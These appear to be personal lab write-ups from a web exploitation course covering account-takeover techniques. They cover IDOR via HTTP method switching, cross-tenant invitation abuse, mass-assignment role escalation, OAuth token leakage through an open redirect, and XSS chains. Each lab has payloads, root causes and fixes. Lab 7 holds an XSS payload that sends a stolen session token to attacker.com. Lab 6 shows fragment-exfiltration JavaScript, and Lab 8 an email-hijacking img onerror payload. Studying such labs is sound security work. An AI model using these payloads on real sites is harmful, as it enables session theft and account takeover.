# Account Takeover (ATO) & Authentication Attacks — Lab Writeups

**Author:** Yagnesh Poojary  
**Course:** Nahamsec Hands-On Web Exploitation  
**Profile:** [TryHackMe](https://tryhackme.com/p/Ryuk77) | [GitHub](https://github.com/VOYAGER-PROBE/web-security-writeups) | [LinkedIn](https://www.linkedin.com/in/yagnesh-poojary-7b7a161a8)

> Personal lab writeups documenting hands-on Account Takeover testing across multiple attack vectors. Each writeup covers the vulnerability concept, exploitation chain, payloads used, and key takeaways for real-world assessments.

---

## Table of Contents

1. [What is Account Takeover?](#what-is-account-takeover)
2. [Lab 1 — ATO via State-Changing IDOR (BOLA)](#lab-1--ato-via-state-changing-idor-bola)
3. [Lab 2 — Multi-Method IDOR (HTTP Method Switching)](#lab-2--multi-method-idor-http-method-switching)
4. [Lab 3 — Cross-Tenant IDOR via Invitation Token Manipulation](#lab-3--cross-tenant-idor-via-invitation-token-manipulation)
5. [Lab 4 — Cross-Tenant Authorization Bypass via Mass Assignment](#lab-4--cross-tenant-authorization-bypass-via-mass-assignment)
6. [Lab 5 — Privilege Escalation via Mass Assignment (Role Manipulation)](#lab-5--privilege-escalation-via-mass-assignment-role-manipulation)
7. [Lab 6 — OAuth Token Leakage via Open Redirect](#lab-6--oauth-token-leakage-via-open-redirect)
8. [Lab 7 — XSS to ATO via Session Token Exfiltration](#lab-7--xss-to-ato-via-session-token-exfiltration)
9. [Lab 8 — XSS to ATO via Email Hijacking (XHR Payload)](#lab-8--xss-to-ato-via-email-hijacking-xhr-payload)
10. [ATO Testing Methodology](#ato-testing-methodology)
11. [Key Takeaways](#key-takeaways)

---

## What is Account Takeover?

Account Takeover (ATO) is an attack where an unauthorized party gains full control of another user's account. ATO is not a single vulnerability — it is an **outcome** achieved through exploiting one or more underlying weaknesses such as:

- IDOR / BOLA (Broken Object Level Authorization)
- Mass Assignment
- OAuth misconfigurations
- XSS chained with session theft
- CSRF combined with email/password change endpoints

**Impact:** Loss of account access for the victim, exposure of personal data, financial fraud, privilege escalation, and full application compromise if an admin account is taken over.

---

## Lab 1 — ATO via State-Changing IDOR (BOLA)

**Vulnerability Type:** IDOR / Broken Object Level Authorization (BOLA)  
**Severity:** Critical  
**Impact:** Full Account Takeover of arbitrary user accounts

### Concept

The application correctly protects **read** operations (GET) with authorization checks but completely fails to apply the same checks to **write** operations (POST). An attacker can modify another user's email address without knowing their password, then trigger a password reset to the attacker-controlled email — completing the account takeover.

### Application Behavior

Normal GET request:
```http
GET /api/v1/user/2 HTTP/1.1
```
Returns the logged-in user's profile.

Normal POST request (email update):
```http
POST /api/v1/user/2 HTTP/1.1

email=ben@hacker.ctf
```
If the email is unchanged, server returns:
```json
{ "error": "Email address not different" }
```

### Step 1 — Test Read Authorization (GET)

```http
GET /api/v1/user/1 HTTP/1.1
```
Response:
```json
{ "error": "You do not have permission to view this user" }
```
GET is protected — authorization check exists for reads.

### Step 2 — Test Write Authorization (POST)

Keep the victim's ID (`/user/1`) but switch to POST with an attacker-controlled email:
```http
POST /api/v1/user/1 HTTP/1.1

email=ben2@hacker.ctf
```
Response:
```json
{ "message": "Email address updated" }
```
**BOLA confirmed** — POST has no authorization check.

### Exploitation Chain
```
1. Attacker sends POST /api/v1/user/1 with email=attacker@evil.com
2. Server updates victim's registered email — no auth check performed
3. Attacker triggers "Forgot Password" for attacker@evil.com
4. Password reset link delivered to attacker's inbox
5. Attacker resets password and logs into victim's account
```

### Root Cause
Developers secured endpoints **per HTTP method** rather than **per route**. Authorization was applied to the GET handler but not the POST handler on the same endpoint.

### Fix
Apply authorization middleware globally across **all** HTTP methods on every route:
```python
if session_user.id != requested_user_id:
    return 403 Forbidden
```
Additionally require current password verification before allowing email changes.

---

## Lab 2 — Multi-Method IDOR (HTTP Method Switching)

**Vulnerability Type:** IDOR via HTTP method switching  
**Key Technique:** Changing GET → POST to bypass access controls

### Concept

This lab reinforces the same method-based access control flaw as Lab 1. Many developers protect the "view" action (GET) but forget the "update" action (POST/PUT/PATCH) on the same resource endpoint.

### Attack Flow

**Baseline:** Logged in as `ben` (user_id: 2). Profile settings trigger:
```http
GET /api/v1/user/2  →  returns ben's profile
POST /api/v1/user/2 with email=ben@hacker.ctf  →  updates email
```

**Testing GET on victim (user 1):**
```http
GET /api/v1/user/1
→ 403 Forbidden: "You do not have permission to view this user"
```

**Switching to POST on victim:**
```http
POST /api/v1/user/1
email=ben2@hacker.ctf
→ 201 Created: "Email address updated"
```

### Key Lesson — Always Test All HTTP Methods

Never stop testing an endpoint after a 403 on GET. Always check:

| Method | Purpose | Often Forgotten? |
|---|---|---|
| GET | Read | Usually protected |
| POST | Create/Update | **Frequently missed** |
| PUT | Replace | **Frequently missed** |
| PATCH | Partial update | **Frequently missed** |
| DELETE | Remove | **Frequently missed** |

**Sequential IDs** (1, 2, 3...) make this immediately exploitable — no enumeration needed. The attacker can guess user 1 is the admin.

---

## Lab 3 — Cross-Tenant IDOR via Invitation Token Manipulation

**Vulnerability Type:** Cross-Tenant IDOR / BOLA — Tenant Isolation Failure  
**Severity:** High  
**Impact:** Unauthorized access to another organization's workspace

### Concept

In multi-tenant SaaS applications, each organization (tenant) should be completely isolated from others. This lab demonstrates a case where an invitation token generated for Tenant A can be reused against Tenant B because the backend validates the **token** and the **organization ID** independently rather than together.

### Application Flow

Legitimate invitation URL:
```
https://target.com/join/2/QWxhZGRpbjpPcGVuU2VzYW1l
                        ^  ^
                   Org ID  Invitation Token
```
- `2` = Hacker Corp (attacker's organization)
- `QWxhZGRpbjpPcGVuU2VzYW1l` = Valid invitation token

### Attack

Modify **only** the organization ID:
```
Original: /join/2/QWxhZGRpbjpPcGVuU2VzYW1l
Modified: /join/1/QWxhZGRpbjpPcGVuU2VzYW1l
```

**Expected response:** `403 Forbidden — Invalid invitation for this organization`  
**Actual response:** `User added to Acme Corp` ✅

### Root Cause

The backend validated:
```sql
SELECT * FROM invitations WHERE token = ?   ✔
```
But failed to validate:
```sql
SELECT * FROM invitations WHERE token = ? AND organization_id = ?   ✘
```

The token and organization identifier were never verified as a bound pair.

### Key Methodology Insight

**Do not be distracted by complex-looking tokens.** Long Base64 strings, hashes, and UUIDs often cause testers to assume security. Always inspect **surrounding parameters** — a single weak integer ID can invalidate an otherwise strong token design.

**Always test multi-tenant boundaries:**
- Org A invitation → Org B endpoint
- Team A resource → Team B access
- Workspace A settings → Workspace B modification

Developers frequently secure dashboards and APIs while overlooking **onboarding and invitation workflows**.

### Fix
```sql
-- Validate token AND organization together
SELECT * FROM invitations
WHERE token = ?
AND organization_id = ?
```
Use unpredictable tenant identifiers. Log and alert on mismatched token/tenant validation failures.

---

## Lab 4 — Cross-Tenant Authorization Bypass via Mass Assignment

**Vulnerability Type:** BOLA / Missing Authorization on Invitation Generation Endpoint  
**Severity:** Critical  
**Impact:** Attacker can generate unlimited invitations for any tenant

### Concept

Extends Lab 3. Instead of manipulating an existing invitation URL, this lab demonstrates generating **new** invitations for arbitrary tenants by supplying an attacker-controlled `org_id` in the POST body of an invitation creation endpoint.

### Attack

```http
POST /generate-join-link HTTP/1.1

org_id=1
```

The server trusts the `org_id` parameter without verifying that the authenticated user belongs to or manages organization 1.

### Why This Is Worse Than Lab 3

| Lab 3 | Lab 4 |
|---|---|
| Required discovering an existing invitation | Creates new invitations freely |
| Dependent on predicting identifiers | No dependency on existing links |
| One-time use per token | Unlimited invitation generation |
| Attacker manipulates existing resource | Attacker becomes unauthorized invitation admin |

### Root Cause

The backend failed to verify:
```python
if user.can_manage_org(org_id):
    generate_link()
else:
    return 403 Forbidden
```

Even if administrators legitimately manage multiple organizations, an authorization check must verify the requester has explicit permission for the specified `org_id`.

### Fix
Derive organization context exclusively from the authenticated session — never trust client-supplied `org_id` for authorization decisions.

---

## Lab 5 — Privilege Escalation via Mass Assignment (Role Manipulation)

**Vulnerability Type:** Mass Assignment — Role Manipulation  
**Severity:** Critical  
**Impact:** Privilege escalation from regular user to super admin

### Concept

Mass Assignment occurs when user-controlled input is automatically mapped to internal object properties without filtering. If a `role` field exists on the user model and the backend blindly accepts it from the request body, an attacker can elevate their own privileges.

### Discovery — Client-Side Asset Analysis

Inspecting `nav.js` (or similar JavaScript files) revealed a hidden field:
```javascript
role: "user"
```

> **Important:** The JavaScript file did not **create** the vulnerability. The backend accepting unauthorized parameters is the real flaw. The JavaScript merely revealed a likely parameter name that **accelerated discovery**. The same field could be found through parameter guessing, API response analysis, or GraphQL introspection.

### Attack

Normal update request:
```http
POST /api/v1/profile/update HTTP/1.1

email=attacker@example.com
```

Modified request with role parameter added:
```http
POST /api/v1/profile/update HTTP/1.1

email=attacker@example.com&role=super_admin
```

If the server accepts this, the attacker's account is now `super_admin`.

### Testing Other Parameters

| Parameter Tested | Result | Likely Reason |
|---|---|---|
| `id=2` | No change | Primary key protected |
| `username=admin` | No change | Explicitly protected |
| `role=super_admin` | **Accepted** ✅ | No allowlist on role field |

### Vulnerable Code Pattern

```python
# Dangerous — maps all request fields to user object
user.update(request.json)

# Also dangerous in other languages
Object.assign(user, req.body)          // Node.js
@user.update(params[:user])            // Ruby on Rails
```

### Secure Code Pattern

```python
# Safe — explicitly allowlist permitted fields
allowed_fields = ['email', 'display_name', 'bio']
safe_data = {k: v for k, v in request.json.items() if k in allowed_fields}
user.update(safe_data)
```

### Impact

```
role=user → role=super_admin
= Privilege Escalation + Authorization Bypass + Potential Full Application Compromise
```
Severity: **Critical** — admin privileges typically provide complete control over users, data, and system configuration.

---

## Lab 6 — OAuth Token Leakage via Open Redirect

**Vulnerability Type:** OAuth Misconfiguration + Open Redirect = Token Leakage  
**Severity:** High  
**Impact:** Theft of OAuth access tokens → Account Takeover

### Concept

This attack specifically targets **OAuth 2.0 Implicit Grant** (`response_type=token`), where the authorization server returns an access token in the URL fragment (`#access_token=...`). Combined with a loose redirect URI validation and an open redirect on the target application, an attacker can steal the token.

### Vulnerability Chain

```
OAuth Misconfiguration (loose redirect_uri)
        +
Open Redirect on target application
        =
OAuth Access Token Leakage → ATO
```

### Why URL Fragments Are Tricky

The access token is delivered in the URL fragment:
```
https://target.com/callback#access_token=abcd1234
```

Fragments (`#...`) are **never sent to the server** — they exist only in the browser. A server cannot log them in access logs. This is why JavaScript is required to capture and exfiltrate them.

### Attack Flow

```
1. Victim clicks OAuth authorization URL
        ↓
2. OAuth server issues token, redirects to:
   https://target.com/openredirect#access_token=abcd1234
        ↓
3. Open redirect forwards browser to:
   https://attacker.com/#access_token=abcd1234
   (Fragment preserved — browser behavior: if redirect has no fragment,
    the original fragment is carried over)
        ↓
4. Attacker's JavaScript reads the fragment:
   window.location="/log/access_token=" + document.location.hash.substr(1)
        ↓
5. Browser sends:
   GET /log/access_token=abcd1234
        ↓
6. Attacker's server receives token in access logs
```

### Why JavaScript Is Necessary

Without JavaScript:
```
GET /   ← server receives only this, no fragment
```
With JavaScript extracting and redirecting:
```
GET /log/access_token=abcd1234   ← server now receives the token
```

### Common OAuth Redirect URI Validation Mistakes

| Validation Type | Example | Vulnerable? |
|---|---|---|
| Exact match | `https://app.com/oauth/callback` | ✅ Secure |
| Wildcard | `https://app.com/*` | ❌ Vulnerable |
| Prefix match | `startsWith("https://app.com")` | ❌ Vulnerable |
| Suffix match | `endsWith("target.com")` | ❌ Vulnerable |
| Substring match | `contains("target.com")` | ❌ Vulnerable |

### Common Open Redirect Endpoints to Test

```
/redirect, /out, /go, /away, /logout, /continue,
/next, /url, /redirector, /forward, /jump, /r, /exit
```

### OAuth Indicators to Hunt For

```
response_type=token
response_type=id_token token
response_mode=fragment
redirect_uri=
client_id=
scope=
```

### Fix
- Use **Authorization Code Flow + PKCE** instead of Implicit Grant
- Enforce exact redirect URI matching — no wildcards or partial matching
- Eliminate open redirects on all application endpoints

---

## Lab 7 — XSS to ATO via Session Token Exfiltration

**Vulnerability Type:** Stored/Reflected XSS → Session Token Theft → ATO  
**Severity:** Critical  
**Impact:** Full account takeover via stolen API/session token

### Concept

If an application exposes session tokens or API keys in JavaScript-accessible API responses (not protected by HttpOnly cookies), an XSS payload can silently fetch that endpoint and exfiltrate the token to an attacker-controlled server.

### Exploitation Flow

**Step 1 — Identify the sensitive endpoint:**
```http
GET /api/v1/me/session
→ { "token": "eyJhbGci..." }
```
The token is returned in the response body — accessible via JavaScript.

**Step 2 — Build the XSS payload (2.js):**
```javascript
var xhr = new XMLHttpRequest();
xhr.open("GET", "/api/v1/me/session", true);
xhr.onreadystatechange = function() {
    if (xhr.readyState === 4 && xhr.status === 200) {
        var token = btoa(xhr.responseText);  // Base64 encode
        fetch("https://attacker.com/?token=" + token);  // Exfiltrate
    }
};
xhr.send();
alert(1);  // Confirm execution
```

**Why Base64 encode?**  
Raw token responses contain special characters that break URL structure during transmission. `btoa()` converts to safe alphanumeric text.

**Step 3 — Inject the XSS payload** into any reflected/stored XSS entry point.

**Step 4 — Decode the received token** from attacker server logs and use it to authenticate as the victim.

### Safe PoC for Bug Bounty Reporting

Never exfiltrate real user data to external servers during bug bounty testing. Use `console.log()` to demonstrate impact safely:
```javascript
fetch('/api/v1/me/session')
  .then(r => r.text())
  .then(data => console.log('Vulnerable Data:', data));
```

### Fix
- Store session tokens in `HttpOnly` + `Secure` cookies — inaccessible to JavaScript
- Implement Content Security Policy (CSP) to block unauthorized external domains
- Apply output encoding to prevent XSS at the source

---

## Lab 8 — XSS to ATO via Email Hijacking (XHR Payload)

**Vulnerability Type:** XSS → CSRF-style email change → ATO  
**Severity:** Critical  
**Impact:** Account takeover via forced email change and password reset

### Concept

When an application allows email changes without CSRF protection or password re-verification, an XSS payload can silently submit a POST request in the victim's browser context — changing their email to an attacker-controlled address. The attacker then triggers a password reset to complete the takeover.

### Why Test on Your Own Account First

Always verify the PoC on your own test account before simulating the attack. This confirms:
1. The request format (headers, parameters) is correct
2. The application lacks CSRF tokens or re-authentication checks on the email change endpoint

### XHR Payload

```javascript
var xhr = new XMLHttpRequest();
xhr.open("POST", "/api/v1/profile/update", true);
xhr.setRequestHeader("Content-type", "application/x-www-form-urlencoded");
xhr.send("email=hacker@hacker.ctf");
```

### Delivery via XSS (img onerror)

```html
<img src=x onerror='var xhr=new XMLHttpRequest();
xhr.open("POST","/api/v1/profile/update",true);
xhr.setRequestHeader("Content-type","application/x-www-form-urlencoded");
xhr.send("email=hacker@hacker.ctf");'>
```

When the victim's browser renders this payload, the `onerror` event fires — executing the XHR in the victim's authenticated session context. The browser automatically attaches the victim's session cookies.

### Full Attack Chain

```
1. Attacker injects XSS payload into vulnerable input field
        ↓
2. Victim visits page containing payload
        ↓
3. XHR executes in victim's browser with victim's session
        ↓
4. POST /api/v1/profile/update → email=hacker@hacker.ctf
        ↓
5. Server processes request — no CSRF check, no password check
        ↓
6. Victim's email updated to hacker@hacker.ctf
        ↓
7. Attacker triggers "Forgot Password" for hacker@hacker.ctf
        ↓
8. Reset link delivered to attacker → password reset → full ATO
```

### Why This Works (No CSRF Protection)

The application trusts the request because:
- The victim's session cookie is automatically attached by the browser
- No CSRF token is required to validate the request origin
- No current password confirmation is required for email changes

### Fix
- Apply output encoding to prevent XSS
- Require current password confirmation for email/credential changes
- Implement CSRF tokens on all state-changing endpoints
- Apply `HttpOnly` + `Secure` flags to session cookies

---

## ATO Testing Methodology

### Step-by-Step Workflow for Any Target

**1. Map all user-related endpoints**
```
/api/v1/user/{id}
/api/v1/profile/update
/settings
/account/email
/password/change
```

**2. Test all HTTP methods on each endpoint**
```
GET → POST → PUT → PATCH → DELETE
```
A 403 on GET does not mean POST is protected.

**3. Test parameter manipulation**
```
Change user IDs: 2 → 1
Add hidden parameters: role=admin, org_id=1
Fuzz parameter names: id, uid, user_id, account_id
```

**4. Check for Mass Assignment**
- Inspect JavaScript files for model field names
- Add unexpected fields to update requests
- Look for role, admin, verified, subscription_tier

**5. Check email/password change flows**
- Is current password required?
- Is there a CSRF token?
- Can the email be changed via API without UI confirmation?

**6. Test OAuth flows**
- Look for `response_type=token` (Implicit Grant)
- Test redirect_uri manipulation
- Hunt for open redirects on the target domain

**7. Check for XSS entry points near sensitive data**
- Does any API return tokens in the response body?
- Are session identifiers stored in localStorage (JavaScript-accessible)?
- Can XSS reach those endpoints?

---

## Key Takeaways

**ATO is a chain, not a single bug.** Most ATOs require combining two or more vulnerabilities: IDOR + missing method protection, XSS + no CSRF protection, OAuth misconfiguration + open redirect.

**A 403 on GET means nothing for POST.** Always test every HTTP method on every endpoint. Authorization must be enforced per route, not per method.

**Mass Assignment is about backend trust.** Client-side JavaScript revealing field names accelerates discovery but is not the vulnerability. The flaw is always the backend accepting unauthorized parameters.

**UUIDs prevent enumeration, not authorization failures.** Once leaked through any feature, a UUID can be replayed just like a sequential ID.

**Test your own account first.** Always verify PoC behavior on controlled test accounts before simulating attacks against other users.

---

*Writeups based on hands-on lab completion from Nahamsec's Hands-On Web Exploitation course*
